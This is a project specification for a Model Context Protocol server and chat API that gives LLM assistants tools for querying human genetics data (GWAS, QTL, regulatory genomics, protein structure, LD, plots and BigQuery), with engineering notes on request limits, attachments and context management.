# genetics-mcp-server - Project specification

## Introduction

genetics-mcp-server is a Model Context Protocol (MCP) server and LLM chat service that provides AI assistants and agents with tools to access human genetics data. The server also acts as a bridge between LLMs and a genetics results REST API, translating tool calls into API requests and formatting responses for AI consumption. External MCP servers such as those from gnomAD or Open Targets can also be added in the set of tools available.

## Purpose and Goals

- Provide an MCP server that exposes genetics data tools to AI assistants
- Enable agentic LLM interactions with genetics data through a FastAPI chat service
- Support multiple transport protocols (stdio, SSE, streamable HTTP) for flexible deployment
- Proxy tools from external MCP servers to aggregate genetics data sources
- Maintain clean separation between tool definitions, execution, and LLM integration

## Key Features

- **Standalone MCP Server**: Connects to Claude Desktop, Cursor, or any MCP client via stdio, SSE or streamable HTTP
- **LLM Chat API**: FastAPI service with streaming responses. Anthropic is the only selectable provider: since `genetics-results-suite-c4s`, `stream_chat` refuses `provider="openai"`, any other non-`anthropic` provider, and any model not starting with `claude-` with a 400 before the stream opens. The `_stream_openai` code path and `OPENAI_API_KEY` stay wired for a future reinstatement
- **Genetics data tools**: Comprehensive access to GWAS, QTL, colocalization, expression, Mendelian disease data, LD, protein annotation, regulatory/functional genomics (open-chromatin atlases, allele-specific methylation, predicted variant effects, MPRA reporter activity), visualizations, and BigQuery for advanced queries
- **Literature and web search**: Integration with Europe PMC, Perplexity, Tavily, and DuckDuckGo
- **External MCP server proxying**: Aggregate tools from remote MCP servers (e.g., gnomAD, Open Targets Platform)
- **Optional IAP/oauth2-proxy authentication**: Protect the chat API via `X-Goog-Authenticated-User-Email` header
- **Per-user API tokens**: Users can create personal bearer tokens for MCP server access, with create/list/revoke management via the chat API
- **Per-user rate limiting**: Sliding window rate limit on chat requests, keyed by user email
- **Per-message size limits**: `_validate_latest_message` (in `chat_api.py`) caps the newest user message's typed-text length (`MAX_MESSAGE_CHARS`, default 50K) and attachment count (`MAX_ATTACHMENTS_PER_MESSAGE`, default 10), rejecting with HTTP 413 before any model call. `_validate_request_size` bounds the request as a whole — total text across **all** messages (`MAX_REQUEST_CHARS`, default 2M, images excluded) and message count (`MAX_MESSAGES_PER_REQUEST`, default 500) — because the per-message check only ever inspects the newest *user* message, leaving a client-sent assistant turn and every replayed history turn unbounded (`genetics-results-suite-e0u`). Applying the per-message cap to every message would have been the tighter rule and the wrong one: replayed tool results are routinely larger than any typed message, so it would reject ordinary long conversations. Attachments are excluded from the text cap: images arrive as `image` blocks and data files (TSV/CSV/Excel) as **reference** text blocks — `[File: <name>] attachment_id=<id> size=<bytes> type=<mime>` plus a short head of the file as a preview, bounded by the browser (contract beside `_FILE_BLOCK_PREFIX` in `chat_api.py`) — both counted toward the attachment limit, not the character limit. The model reads the file itself through `run_analysis` inputs. A `[File:` block over `MAX_FILE_BLOCK_BYTES`, in the newest message or any replayed turn, is refused with 413 naming the client bug: a client that inlines the whole file is caught here rather than at the request cap or the model's context limit. The frontend mirrors these limits for immediate feedback (`LLMChat.tsx`; the block cap in `fileReference.ts`). Bulk data should be attached as a file rather than pasted
- **Inline image markers are stripped before the model call**: the frontend carries a generated plot inside the assistant's *text* as `[IMAGE:<format>:<alt>:<base64>]`, one marker shape that survives both rendering and persistence. Replayed verbatim that is base64 the model cannot read, charged as text on every later turn — measured at ~180k tokens added per plotted turn, reaching the 1M window in six turns and failing with `prompt is too long`. `_strip_image_markers` (in `chat_api.py`) replaces each payload with `[image shown to the user: <alt>]` for every role, mirroring what `llm_service` already does to a tool result's image bytes. It is a belt, not the fix, and the client-side causes were two: `ChatPage` attached `content_json` only to the copy it saved, so a **live** session replayed `content` while a reloaded one (which comes back with `content_json`) did not; and a turn that never delivered `done` — stopped by the user, or a dropped connection — is stored with `content_json` NULL and therefore replays `content` however it is loaded. Both are fixed in `LLMChat.tsx`, but only the belt covers a client that is not this frontend. `MAX_REQUEST_CHARS` does count these markers, but at 2M characters it sits above what the model will accept for base64-heavy text, which tokenises at roughly one token per character
- **Attached images are downscaled before the model call**: `_shrink_image_block` (in `chat_api.py`) re-encodes any base64 `image` block whose long edge exceeds `_MAX_IMAGE_EDGE` (1568 px, the size Anthropic itself resizes down to) — JPEG stays JPEG, everything else becomes PNG — off the event loop via `asyncio.to_thread`. Anthropic refuses an image over 8000 px with a 400, and since the browser replays the original attachment bytes on every later turn, one such image failed every turn after it in that conversation (seen in production 2026-10-06). A picture over `_MAX_IMAGE_PIXELS` is refused with 413 from its header before decoding; The provider accepts only JPEG, PNG, GIF and WebP and refuses anything else, or a declared media type that does not match the bytes, with a 400 on that turn and on every replay, while the browser attaches any `image/*` file. So an image in another format Pillow can decode is re-encoded as PNG whatever its size, a wrong declared media type is corrected, and an image Pillow cannot decode or a zero-byte one is replaced by a text note saying it was not sent (the browser also skips an empty clipboard image at paste time). Pillow is pinned directly in `pyproject.toml` for this
- **File attachments**: Upload/download/delete endpoints in `routers/chat_history.py` store files on disk (`ATTACHMENT_STORAGE_PATH`) with metadata in the `chat_attachments` table. Files are classified as `image`, `tsv`, or `excel`; `.txt` and `text/plain` count as `tsv`, since a table from a cluster or a text editor is a `.txt` as often as a `.tsv` and browsers send it with no useful MIME type. A text upload that begins with the RTF signature is refused with HTTP 400 naming the fix (TextEdit's Format > Make Plain Text): TextEdit saves rich text by default, and the markup parses as garbage columns. The browser makes the same check on the picked file, because an upload refusal does not reach the user as text — the turn goes on with an `upload failed` block — so only a check before the upload can show the message. Excel is a binary format, so `.xlsx`/`.xls` uploads are parsed to TSV at upload time via `excel_to_tsv()` (polars `read_excel`, calamine/`fastexcel` engine; all sheets, each prefixed `# Sheet: <name>` when multiple) and the parsed text is stored as a `.tsv` sidecar (`text_path` column); a file that fails to parse is rejected with HTTP 400 and nothing is written. A data file (`tsv` or `excel`) over `sandbox_client.MAX_INPUT_BYTES` is refused with HTTP 400 and an ask for an extract, because a data file is only analysed by delivering it to the sandbox; Excel is measured on its TSV sidecar, which is what is delivered. Images keep `MAX_ATTACHMENT_SIZE`. `run_analysis` delivers an Excel attachment as that sidecar, with type `text/tab-separated-values` and the name the script asked for, or `<file_name>.tsv` when it gave none, passed through `_sanitised_input_name` like any delivered name (so the model reads it by the name `inputs_delivered` reports), since the sandbox image has no spreadsheet parser. The download endpoint serves the original bytes by default, or the model-ready text via `?as=text` (parsed TSV for excel, original for tsv/csv). The frontend uploads every attachment before the turn is sent, because the upload is what produces the `attachment_id` the model reads the file by; it parses Excel→TSV client-side with SheetJS (`excelToTsv.ts`) only for the preview and the size check, so the server-side parse is what the sandbox is delivered. `?as=text` is available for any client that wants the parsed text back
- **Cost logging**: Estimated USD cost logged for every Anthropic API call based on token usage and model pricing
- **Context usage tracking**: `get_context_window()` in `cost.py` maps model families to context window sizes (tokens); pricing in the same module is keyed by family and version, so a price change between releases (Sonnet 5, Haiku 4.5, Fable 5.1's cache reads) is a row, not a rename. During streaming, `usage` SSE events are emitted after each agentic loop iteration, enabling the frontend to display a live context usage progress bar. The browser acts on the reading: past 50% of the window it advises a new chat and says why (a bigger context makes every answer slower, dearer and less accurate), and past 90% it refuses to send until one is started
- **Replayed tool results are cleared past a budget**: `_prune_replayed_tool_results` (in `llm_service.py`) runs once per turn over the history the client sent, after the orphan-block sanitiser and before the cache breakpoint is marked. Once the serialised history passes `HISTORY_PRUNE_TRIGGER_CHARS` it replaces `tool_result` contents, oldest first, with a one-line `[CLEARED: …]` note naming the tool and the size and telling the model to call the tool again if it needs the data; the last `HISTORY_PRUNE_KEEP_TURNS` assistant turns keep theirs whatever the size. How much it removes is the prompt-cache design. The browser replays the whole unpruned history every turn and nothing records what an earlier turn cleared, so the cleared set has to be a function of the history alone that holds still while the history grows: a pass rewrites the cached prefix from the first cleared result onward. The amount removed is therefore a whole number of `trigger − target` steps — it does not change until the history has grown by another step, and since the pass is oldest-first over messages that never change, every turn inside a step clears exactly the same results. That is one cache rewrite per step; clearing "until under the target" moves the boundary on every turn that adds anything, which measured on production as a 180–310k-token rewrite on most turns of the longest sessions. When the kept turns hold so much that the amount cannot be reached, the boundary follows them until it can. Measured over four months of production (`genetics_chat_logs.stdout`, every `API call iteration=` line): tool results were 81% of the replayed characters in every session that passed a quarter of the window, `search_phenotypes` alone 16.6M characters. The limits are characters because the server has no tokenizer; JSON tool output runs about three characters per token. The client's stored transcript is untouched: the browser still replays everything, and the server clears the same results again on every request
- **Server-owned chat turns**: a turn runs as a registry task that outlives the HTTP response; the browser reattaches by sequence number after a lost connection and the server writes the assistant message itself (see "Server-owned turns")
- **Chat history persistence**: SQLite-based storage of conversation threads. Assistant turns persist both their content blocks (`content_json`: text + `tool_use`) and the tool outputs (`tool_results_json`: the `tool_result` blocks). Persisting tool results means a **resumed** conversation replays the actual data the model saw, not just its prose summary — preventing factual drift across turns/sessions (see "Tool result persistence" under Architecture decisions)
- **Configurable prompts**: Per-user LLM configuration stored in database
- **Instructions**: Users store named sets of their own instructions and select one per chat; the chat request carries only the set id and the server appends the stored text to the system prompt as a second cached block (see "Instructions" below)

## Technical implementation considerations

- polars should be used to process tabular data from the genetics API
- matplotlib is used only by `sdk/plots.py`, the standard figures a sandboxed script draws; the servers never import it
- Asynchronous code execution using async/await with httpx for HTTP calls
- The MCP server uses FastMCP from the mcp library for tool registration
- Tool definitions are shared between MCP server and LLM service via a common module
- Error responses from tools should include `success: false` and an `error` field
- Large tool results are truncated to prevent context overflow in LLM conversations
- External tool errors should not cause problems for the server or clients; log and return error response

## Available tools

### Search tools

| Tool | Description |
|------|-------------|
| `search_phenotypes` | Look up phenotype codes by disease/trait name. Each hit carries the phenotype's identity, counts and what data exists for it; the index's ranking diagnostics (`search_strings`, `match_score`, `rank_score`, `matched_key`) are dropped at the executor, since the model never acted on them and they doubled the size of what was the largest replayed tool output in production. Optional `resource` restricts hits to one resource and is the only way to find a sandbox custom GWAS run (the run name being the phenotype) an endpoint of the FinnGen R12 sex-specific or recessive GWAS, or a FinnGen phenotype PC: those are on-request datasets results-api keeps out of every search that does not name them. The resources are named in the description only where the deployment serves them (see `on_request_datasets` below) |
| `search_genes` | Look up gene symbols and genomic positions |
| `lookup_variants_by_rsid` | Convert rsIDs to variant IDs (chr:pos:ref:alt format) |
| `lookup_phenotype_names` | Batch translate phenotype codes to human-readable names |
| `get_gene_group_members` | Enumerate member genes of an HGNC gene group / family by `group_id` or `group_name`, returning symbols + genomic coordinates. Olfactory receptors are **excluded by default** (`exclude_olfactory=true`) since they are GPCRs that dominate large families by count; pass `exclude_olfactory=false` for full membership. Calls the API (`GET /api/v1/gene_group/members`), not BigQuery. For whole-group BigQuery joins (e.g. cis-pQTL colocalizations for all GPCRs), prefer filtering `gene_annotations_v` on `gene_group_ids`/`gene_group_names` directly |
| `normalize_gene_symbols` | Resolve gene symbols / aliases / previous symbols to current approved HGNC symbols (exact, not fuzzy); returns mappings + unresolved inputs. Calls the API (`GET /api/v1/gene/normalize`), not BigQuery |

### Credible set tools (fine-mapped GWAS results)

| Tool | Description |
|------|-------------|
| `get_credible_sets_by_gene` | Get credible sets for variants near a gene (gene body ± `window`, default **500 kb**). The wide default is deliberate: the strongest signal attributed to a gene can sit several hundred kb away (e.g. a long-range regulatory variant), so a narrow window can silently drop the top hit |
| `get_credible_sets_by_variant` | Find associations containing a specific variant |
| `get_credible_sets_by_region` | Get credible sets overlapping a `chr:start-end` region across resources, for loci defined by coordinates rather than a gene or variant. Same `summarize` semantics as the by-variant tool; variant-level rows are capped at 500 inline with `truncated` set |
| `get_credible_sets_by_phenotype` | Get all GWAS associations for a phenotype. With `resource` set to a sandbox custom GWAS release (named in the hint a deployment serving one gets) it serves a user's own run's SuSiE sets, read by results-api straight from the userresults bucket; only the per-phenotype credible-set tools reach those runs, the by-gene/variant/region ones do not, and the prompt allows it only when the user asks about their own or a custom GWAS |
| `get_credible_set_leads_by_phenotype` | One row per credible set: its lead variant (flagged lead, else highest PIP, ties by p-value). The cheap way to enumerate a trait's independent signals without pulling every member variant |
| `get_credible_set_by_id` | Get all variants in a specific credible set |
| `get_credible_sets_by_qtl_gene` | Get QTL associations where a gene is the molecular trait. `summarize` defaults to **true** (credible set-level), like the sibling credible-set tools — see Architecture decision 7. Also the correct tool for **gene-based caQTL** questions: a caQTL trait is a chromatin peak, and the underlying `all_cs_qtl_file` resolves the Open4Gene peak-to-gene link (cell-type-matched), so `trait` holds the linked gene symbol while `trait_original`/`cs_id` keep the peak id. Peak-vs-gene coordinate matching is NOT a substitute — linked peaks sit up to ~1 Mb away and most peaks near a gene are not linked to it |
| `get_credible_sets_stats` | Get summary statistics of credible sets for a dataset |

### Gene data tools

| Tool | Description |
|------|-------------|
| `get_gene_expression` | Get tissue-specific gene expression levels (bulk, e.g. GTEx) |
| `get_cell_type_expression` | Single-cell expression by cell type from human CZ CELLxGENE Discover datasets with raw integer counts on supported assays, primary cells only, `level` summary or dataset; log1p CP10K. Strips an Ensembl version before calling. Offered only where `CELL_TYPE_EXPRESSION_ENABLED` is true and `CONFIG_PROFILE` is in `CELL_TYPE_EXPRESSION_PROFILES`, via `Settings.disabled_tools`: the flag follows whether the deployment gives results-api a release pointer, so the tool is advertised only where the endpoint can answer; results-api's 404 "not configured" and 503 (no release loaded yet) come back as `error_code` `not_available` / `release_not_loaded`. SDK: `genetics.cell_type_expression()` At summary level, rows results-api marks `low_support` are left out and counted in `low_support_rows_hidden` unless `include_low_support` is true (the SDK function takes the same argument). |
| `get_gene_disease_associations` | Get Mendelian disease relationships from GenCC curation submissions and the Monarch Initiative KG |
| `get_protein_features_at_variant` | For genomic variants, the residue each one changes (from the protein structure release's variant-to-residue map), the sequence features covering it with their `evidence_tier`, and its pLDDT, one result per (variant, protein). The three protein structure tools are offered only where `PROTEIN_STRUCTURE_ENABLED` is true and `CONFIG_PROFILE` is in `PROTEIN_STRUCTURE_PROFILES`, via `Settings.disabled_tools`, are `sdk_replaceable` (a script uses `genetics.protein_structure` and `genetics.structure`), and are withheld from `/mcp` by `_mcp_disabled`. A variant with no residue row is reported as exactly that (`variants_without_residue_row`); results-api's 404 for an unregistered route or source maps to `not_available` and its 503 to `release_not_loaded`. The same release is reachable through `get_variant_annotations(source="protein")`, so that source follows the layer: the executor refuses it with `not_available` where `Settings.protein_structure_offered` is false (the sandbox image has no settings and leaves it to results-api), and the `/mcp` handler in `register_mcp_tools` refuses it whenever any of the three tools is in the registration's `disabled_tools`. On the code surface the layer is SDK functions, and `prompt_blocks.protein_structure_sdk_rule` emits its prompt block only where `protein_structure_offered` is true |
| `get_3d_distance_between_variants` | Cα distance, PAE and lower pLDDT for every pair of the given variants that fall on one protein, computed by `sdk/structure.py` on the model files and PAE rows the executor fetches for just those residues. A pair no single model file contains gets `status: no_shared_model_file` and no number; `same_residue` and `different_proteins` are the other non-measured answers |
| `get_3d_neighbourhood` | The residues within `radius` of one residue (a variant's, or `protein` + `position`), PAE-filtered where the release has PAE, each with distance, PAE and pLDDT, and optionally which of a list of variants fall among them. `pae_filter_applied` says whether the filter was used; the defaults are `sdk/structure.py`'s |
| `get_exome_results_by_gene` | Get rare variant burden test results (genebass filtered to p < 1e-4, IBD exome-wide significant only) |
| `get_exome_results_by_variant` | Exome results for one specific variant across exome resources — the rare-variant counterpart to `get_credible_sets_by_variant` |
| `get_exome_results_by_region` | Exome results overlapping a `chr:start-end` region; rows capped at 500 inline with `truncated` set |
| `get_exome_results_by_phenotype` | Get exome variant results for a specific phenotype across all genes (genebass and IBD) |
| `get_gene_based_results` | Get gene-level burden test results from genebass, BRaVa, IBD, BipEx2, and SCHEMA (genebass and BRaVa rows filtered to p < 1e-4) |
| `get_gene_based_results_by_phenotype` | Get gene burden results for one phenotype from the unfiltered per-trait table: a summary by default, the named genes' rows with `genes` (the tested-and-null check), or a ranking capped inline with `summarize=false` |
| `get_nearest_genes` | Get genes nearest to a variant position |
| `get_genes_in_region` | Get all genes in a genomic region |

### Regulatory and functional genomics tools

Four evidence types that must not be conflated, because a user question about "regulatory effect" maps to a different one depending on wording: a measured accessibility **atlas** (`open_chromatin`), an accessibility **QTL** (caQTL, reached through the credible-set tools above), an **in-silico prediction** (`variant_effect`), and a **measured reporter assay** (`mpra`). Each tool description states which it is. The gene-keyed variants all select by genomic coordinates (gene body ± `window`, default **500 kb**) rather than by `gene_most_severe`, since most-severe-consequence attribution misses exactly the nearby regulatory variants these datasets are about.

| Tool | Description |
|------|-------------|
| `get_asm_qtl_by_variant` | Allele-specific methylation QTL (ASM-QTL) for a variant: associations with CpG/MDS methylation rates, effect sizes, methylation rate on reference vs alternative haplotype, primary/secondary variant rank. `resources`: `decode_cpg`, `decode_mds` |
| `get_asm_qtl_by_gene` | ASM-QTL for variants near a gene (gene body ± `window`), at most `limit` rows |
| `get_peak_to_genes`, `get_gene_to_peaks` | Open4Gene peak-to-gene **links** with the cell type each link was significant in — which gene a regulatory region acts on, and its inverse. This is what turns a caQTL peak id into candidate target genes; distinct from the open-chromatin atlas tools below, which measure accessibility and carry no link evidence |
| `get_open_chromatin_by_peak` | One atlas peak by its `chr-start-end` id, with every cell_type/tissue/condition row recorded for it |
| `get_open_chromatin_by_variant`, `get_open_chromatin_by_region`, `get_open_chromatin_by_gene` | Measured open-chromatin **atlas** peaks (scATAC/snATAC/bulk-ATAC/chromHMM) overlapping a variant position, a region, or a gene's window, labelled by `cell_type`, `tissue`, `life_stage` and `condition` so cell-type specificity can be reported. `resources`: `marderstein`, `li_brain_atac`, `catlas`, `epimap`, `calderon_immune`, `rosmap_brain` |
| `get_regulatory_elements_by_variant`, `get_regulatory_elements_by_gene` | ENCODE regulatory hub (`ccre_v`, `ccre_gene_links_v`, `encode_biosamples_v`, `tf_motif_sites_v`) via db-api. By variant (`variant` or `chrom` + `position`, `padding` default 150 bp): the cCREs at or near the position with class, `distance_bp`, an activity summary (distinct active biosamples, top organs / terms / activity classes), rE2G-linked genes (self-promoter links returned and flagged), bound TFs and the motif sites covering the position — three concurrent statements, arrays summarised in SQL. By gene: the cCREs rE2G links to the gene, self-promoters excluded by default, `min_biosamples`, at most `limit` rows with `total_count`; the gene's chromosome is resolved from `gene_annotations_v` first. Every statement on a partitioned ENCODE view carries a literal `chr` and names its columns; `organ` / `biosample` match `encode_biosamples_v` exactly, case-insensitively. Offered only where `ENCODE_REGULATORY_ENABLED` is true and `CONFIG_PROFILE` is in `ENCODE_REGULATORY_PROFILES`, via `Settings.disabled_tools`; `sdk_replaceable` |
| `get_variant_effect_by_variant`, `get_variant_effect_by_gene` | In-silico **predicted** variant effect on chromatin accessibility: ChromBPNet (`model=chrombpnet`) per cell type/tissue with `score`/`mlog10p`/`quantile_rank`/`is_significant`, FLARE (`model=flare`) as a pan-context score with null cell type. `resources`: `marderstein` |
| `get_mpra_by_variant`, `get_mpra_by_region`, `get_mpra_by_gene` | **Measured** cis-regulatory allelic activity from a massively parallel reporter assay (Siraj et al. 2026). One long row per `cell_line` — `meta` (cross-cell-line meta-analysis) or K562/HEPG2/SKNSH/HCT116/A549 — carrying `emVar` (allele modulates reporter expression), `active`, `log2Skew` (signed allelic effect), `log2FC`, and their `*_mlog10p`. Coverage is partial (fine-mapped GTEx/UKBB/BBJ plus control common variants), so absence ≠ no effect. `resources`: `siraj_mpra` |
| `get_mpra_pip_concordance_by_gene` | Joins FinnGen fine-mapped credible sets (`credible_sets_v`, filtered to `resource` + `pip >= min_pip`, default 0.1) to the MPRA cross-cell-line meta row on the shared variant key, for variants near a gene — the regulatory-buffering check of whether credibly causal variants are measurably active. Ordered `emVar` then PIP. Distinct from `get_mpra_by_gene`, which returns MPRA rows without the PIP cross-reference |

The two ENCODE hub tools are gated twice, like the protein structure tools:
`ENCODE_REGULATORY_PROFILES` in `config/settings.py` names the profiles that may offer them,
and `ENCODE_REGULATORY_ENABLED` is the deployment's claim that its BigQuery dataset has the four
views loaded (`Settings.encode_regulatory_offered` is both). The four views and the SDK
functions follow the profile alone, daly and finngen both: the suite's deploy preflight scans
every view a profile exposes, so a profile is added to them only once its tables are loaded,
and the flag is what keeps the tools off a deployment whose dataset lacks them. The hub's science,
tool, SQL and SDK rules are four prompt blocks (`encode_hub_blocks()` in
`config/prompt_condensed.py`, shared by both `PROMPT_VARIANTS` entries), each rendered only
where the hub is offered by `on_encode_profile`: the views are reached from `query_database` and
`run_analysis` as well as from the tools, so a tool-name gate alone would leave a prompt naming
views its dataset does not have. The tool-usage block additionally requires both tool names;
the SQL block requires `query_database` or `run_analysis`; the SDK block requires `run_analysis`
and is excluded where the tools are listed, so it reaches the code surface only and points it at
`genetics.regulatory_elements_by_*` ahead of raw SQL.

### Other genetics tools

| Tool | Description |
|------|-------------|
| `get_colocalization` | Find traits sharing causal signals at a variant |
| `get_colocalization_by_credible_set` | Colocalizations of ONE credible set (resource + phenotype + `cs_id`), so the result is that signal's partners rather than everything at the position. `dual_format` returns both traits' columns |
| `get_resource_metadata` | Harmonized per-trait metadata for a resource, or of the codes named in optional `phenotypes` — one named trait of a large resource, which the row cap would otherwise truncate (trait names, sample sizes, sub-studies of a collection) — the per-trait rows behind `list_datasets`' aggregates |
| `get_dataset_display_names` | Display-name overrides keyed by the raw `dataset` column value, for rendering results |
| `list_datasets` | List all datasets with descriptions, provenance, sample-size stats, and supported products |
| `get_summary_stats` | Get summary statistics (p-value, beta, SE, allele frequencies) for specific variant-phenotype pairs; a sandbox custom GWAS run is reached with its release's resource and the run name as the phenotype, named in the hint where the deployment serves one |
| `get_summary_stats_by_region` | Every summary stat record in a `chr:start-end` region for one or more phenotypes — the full association profile of a locus, including sub-threshold variants credible sets omit. Phenotypes are REQUIRED (sumstats are stored per phenotype); rows capped at 500 inline |
| `get_hla_by_phenotype` | Every imputed classical HLA allele tested against one or more phenotypes (187 alleles across HLA-A/-B/-C/-DPB1/-DQA1/-DQB1/-DRB1/-DRB3/-DRB4/-DRB5, FinnGen R14) — the interpretable answer whenever a signal lands in the MHC, where SNP sumstats are unreadable because of the LD. Optional `genes` filter. Read `mlog10p`, not `pval` (it underflows to 0 at these effect sizes), and check `info`: a rare allele imputed below 0.5 yields a huge unstable beta that is an artifact |
| `get_hla_by_allele` | The inverse — every phenotype one HLA allele is associated with, across all 2,808 FinnGen R14 endpoints (a PheWAS of the allele; MHC pleiotropy across autoimmune traits is the norm). Goes through BigQuery `hla_associations_v` because the per-phenotype files results-api serves cannot span traits. Allele names are gene-stripped and two-field (`B*27:05`); a written `HLA-` prefix is stripped for the caller. Filtered to `min_info` 0.5 by default |
| `get_dosage_sensitivity` | pHaplo / pTriplo dosage-sensitivity scores for a list of genes (Collins et al. 2022, 18,641 autosomal protein-coding genes from rare CNVs in 950,278 individuals). Executor-side SQL over BigQuery `dosage_sensitivity_v`. Symbols are matched case-insensitively against the current symbol, the GENCODE v19 symbol the paper published and the Ensembl ID in one pass, so a gene renamed since 2013 still resolves. `haploinsufficient`/`triplosensitive` are the paper's own cutoffs (0.86 / 0.94) returned as columns |
| `get_rcnv_associations` | Rare-CNV gene associations: which HPO phenotype group a DEL or DUP of a gene is associated with (54 groups x {DEL, DUP} x 17,263 genes). Executor-side SQL over BigQuery `rcnv_gene_associations_v`, LEFT JOINed to `phenotypes_v` for the readable name. At least one of `gene` or `phenotype`; `phenotype` takes an HPO id in either spelling, `UNKNOWN`, or a case-insensitive substring of the phenotype name, because `search_phenotypes` does not index this BigQuery-only dataset. The 65% of rows that are "tested, no estimate" (NULL in every statistic column, `beta` through `mlog10_fdr_q_secondary`) are excluded unless `include_no_estimate`; `significant_only` applies the paper's full rule, both tiers plus the secondary-evidence gate |
| `get_variant_annotations` | Get variant annotations (consequence, allele frequency, rsID, enrichment) by variant, region, gene, or batch variants. `source` is `finngen` (default) or `gnomad` (4.1.1); the gnomad row's `consequences` is a JSON string, `NA` when none, with the same keys as the typed array in the `gnomad_variant_annotation_v` view — the view is the route for joins and bulk questions. `version` is the source's release, relayed from results-api's `X-Dataset-Version` header |
| `get_myvariant_annotations` | Get clinical/functional annotations from myvariant.info (ClinVar, CADD, functional predictions, cancer data). Chat-backend only — excluded from MCP server |

### LD tools (through results-api)

| Tool | Description |
|------|-------------|
| `get_ld_between_variants` | LD between two specific variants: r2 and D' from the FinnGen LD server's panels (`sisu42` default), signed r and r2 from `finngen_r12` where results-api serves it. Results-api's pair route, so an empty answer on an own panel means below the floor with both variants present |
| `get_variants_in_ld` | All variants in LD with a query variant within a window, same panels and statistics |

Both take `fields` (any of `r`, `r2`, `d_prime`; default every statistic the panel carries)
and relay results-api's refusal when a panel lacks one. The executor adds no LD semantics of
its own beyond the "other variant" extraction and the strongest-first sort: which pairs a
panel holds, how far apart a pair may be and what an empty answer means are results-api's
(`GET /ld/panels` states each own panel's `r2_floor` and `max_distance`, echoed on every
result as `fields`, `r2_floor`, `max_distance`, null for the upstream).

### Visualization tools

| Tool | Description |
|------|-------------|
| `analyze_variant_list` | Analyze a list of variants for shared phenotype associations, QTL patterns, tissue enrichment, and nearest genes |

Figures are not tools: `genetics.plots` (`sdk/plots.py`) holds the standard ones — a
locuszoom, a phewas, an upset, the line-models figure, a forest plot, a volcano and a protein
track — as functions a
`run_analysis` script calls, and the figure comes back as an artifact. The upset is the general one: it
takes any sets a script has in hand (members, a frame of membership columns, or
intersection counts already tallied) and draws them one way, in greys, with every count
outside the bar it counts. The line-models figure takes what `genetics.linemodels` returned
and draws each model's line and 95% region with the variants coloured by assignment.
The forest is general the way the upset is: it takes any frame with one estimate per row and
a standard error or interval bounds, and draws the table a journal prints — labels, an
interval panel, and the estimate, interval and p-value in text beside it. The caller says
what the numbers are (`scale="linear"`, `"log_ratio"` or `"ratio"`) rather than the function
guessing, because a log odds ratio and a per-s.d. beta look the same in a frame. Grouping,
several series on one row, a pooled diamond (inverse-variance fixed or DerSimonian–Laird
random, with I² and the heterogeneity p returned) and the handling of what real results
contain — a null estimate, a missing standard error, an interval from a model that did not
converge — are in the function's docstring, which is the spec.
The volcano takes the same kind of frame — an effect and a p-value per row — and the same
`scale`, and draws effect size against -log10 p with what passes the threshold coloured by
direction and named. It has no default threshold: `significance` is a p-value,
`"bonferroni"` or `"fdr"`, and `n_tests=` carries the number of tests when the frame was
already cut to its hits — `gene_burden(gene=...)` returns Genebass and BRaVa rows that
way, and credible sets are hits by construction — since a correction over the survivors is
far too lenient. The y axis is always the raw p-value with the
correction drawn as a line on it; an effect-size line (`min_effect`) is a display filter and
is documented as not being a test. What real tables contain is handled in the function and
listed in its docstring: a p-value of 0, estimates from models that did not converge, one
association hundreds of orders of magnitude past the rest, a gene tested under several masks.
Drawn with a point per phenotype it is the PheWAS volcano of one variant, and takes the two
encodings FinnGen's LAVAA viewer reads that figure with: `ring=` marks the associations
fine-mapped to the variant (a boolean column, or `pip` above `ring_min`), and `hulls=True`
outlines each `colour=` category's hits with their convex hull, so a category the variant
moves in both directions shows as a hull across the null.
The protein track (`protein_track`) puts findings on a protein's amino-acid axis: a row per
feature type (TED domains and UniProt domains, repeats, zinc fingers and regions unless the
caller names others) with overlapping features stacked in lanes and the evidence tier drawn
as the fill of the box, pLDDT in AlphaFold's four bands, a heatmap row per per-residue score
column, and the caller's own rows of positions as ticks, lollipops or spans. It fetches
`protein_residues` and `protein_features` itself unless handed the frames, and draws only the
`is_owner` row of a position that several model windows cover; residues that repeat
positions without that column are refused rather than drawn from whichever row comes first.
Where a stretch has more residues than the figure has pixels across, the strips are binned
to one column per pixel, because the renderer would otherwise resample them and drop
residues by position rather than by value: pLDDT shows the lowest band present in a column,
and each score the reduction its caller named (`max` unless told `min` or `mean`), with the
rules printed under the figure. A score column where low is the finding is named with
`"higher_is": "light"`, which draws its low end dark and bins by `min` unless told otherwise.
Missense predictor rows (`predictors=`, fetched through `protein_scores` unless the long frame
is passed as `predictor_scores=`) are one heatmap row per predictor of its `percentile`,
turned so that dark always means more damaging: the percentile ranks the raw score ascending,
so a lower-is-more-damaging predictor is drawn as `100 - percentile`. Which end is damaging
comes from the frame's `direction` column, else from `SCORE_DIRECTIONS` in
`sdk/_structure_contract.py`, and a frame that carries `damage_percentile` is drawn from it
as it stands. A frame the track cannot trust is refused rather than drawn: `percentile` and
`damage_percentile` that disagree for the stated direction, rows of one predictor that
state two directions, and a predictor with two rows for a position (rows of another
accession are left out by the `accession` column and reported; without it they would merge); a predictor neither states is left out and named in the note
rather than drawn with an unknown dark end. A predictor row bins by the mean of the oriented
percentile over a column's scored residues (`predictor_bin="max"` keeps the most damaging
one instead), because the maximum of many ranks is near 100 everywhere; it draws a residue
without a score as missing, and the note names each predictor's licence tag. Like the client functions it reads, it only works where the
structure layer is offered.

### BigQuery tools (fallback for complex queries)

| Tool | Description |
|------|-------------|
| `query_database` | Execute custom SQL against genetics views (fallback for queries specialized tools cannot handle) |
| `get_database_schema` | Get schema for BigQuery views before writing queries. Accepts optional `table` parameter to get just one table's schema. Returns resource metadata with aliases, column descriptions, allowed filter values, and example SQL queries |

BigQuery contains multiple tables beyond just credible sets — including exome/burden test results, colocalization, and more. The `get_database_schema` tool discovers all available tables.

